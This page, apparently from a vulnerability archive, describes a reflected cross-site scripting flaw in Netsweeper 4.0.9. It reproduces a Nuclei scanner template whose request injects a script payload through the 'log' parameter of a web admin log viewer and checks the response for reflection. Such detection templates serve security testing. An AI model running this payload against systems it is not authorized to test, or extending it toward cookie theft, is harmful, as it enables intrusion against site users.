---
title: 'netsweeper-rxss: Netsweeper 4.0.9 - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: netsweeper
product: Netsweeper
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/netsweeper/netsweeper-rxss.yaml
biupoc_url: https://poc.biu.life/ti/412UgymCi67pSXbNLQWIccdce1__O0uUcurhPyfxaafI-WSY6MPymm4M0Dksc43CivV4oXEB8wcixJN7I7jBstOrcE-JcAatRA
references:
- https://github.com/daffainfo/my-nuclei-templates/blob/main/netsweeper-rxss.yaml
- https://vulners.com/zdt/1337DAY-ID-24027
- https://packetstormsecurity.com/files/133727/Netsweeper-4.0.9-Multiple-Vulnerabilities.html
- https://www.cvedetails.com/product/22604/Netsweeper-Netsweeper.html
- https://vulners.com/search/vendors/netsweeper/products/netsweeper
- https://feedly.com/cve/vendors/netsweeper
---

# netsweeper-rxss: Netsweeper 4.0.9 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/412UgymCi67pSXbNLQWIccdce1__O0uUcurhPyfxaafI-WSY6MPymm4M0Dksc43CivV4oXEB8wcixJN7I7jBstOrcE-JcAatRA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Netsweeper
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Netsweeper 4.0.9 contains a cross-site scripting vulnerability. An attacker can execute arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.

## PoC

```yaml
id: netsweeper-rxss

info:
  name: Netsweeper 4.0.9 - Cross-Site Scripting
  author: daffainfo
  severity: high
  description: Netsweeper 4.0.9 contains a cross-site scripting vulnerability. An attacker can execute arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.
  reference:
    - https://packetstormsecurity.com/files/download/133034/netsweeper-issues.tgz
    - https://www.exploit-db.com/exploits/37930
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-80
  metadata:
    max-request: 1
  tags: edb,xss,packetstorm,netsweeper,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/webadmin/reporter/view_server_log.php?server=localhost&act=stats&filename=&offset=1&count=1000&sortorder=&log=%3C%2Fscript%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E&offset=&sortitem=&filter='

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '</script><script>alert(document.domain)</script>'

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100823d19ab78234e00dad8ce4a498909c95cb8e75c552e28d10089ba3d5b1bb37f02201609ba61bb6a1121febb82bfcae308c323001325ac7dcda9e62bf4b2274fe1b2:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_netsweeper-rxss-netsweeper-4-0-9-cross-site-scripting.yaml`](../../pocs/2025/2025_netsweeper-rxss-netsweeper-4-0-9-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/netsweeper/netsweeper-rxss.yaml
- https://github.com/daffainfo/my-nuclei-templates/blob/main/netsweeper-rxss.yaml
- https://vulners.com/zdt/1337DAY-ID-24027
- https://packetstormsecurity.com/files/133727/Netsweeper-4.0.9-Multiple-Vulnerabilities.html
- https://www.cvedetails.com/product/22604/Netsweeper-Netsweeper.html
- https://vulners.com/search/vendors/netsweeper/products/netsweeper
- https://feedly.com/cve/vendors/netsweeper
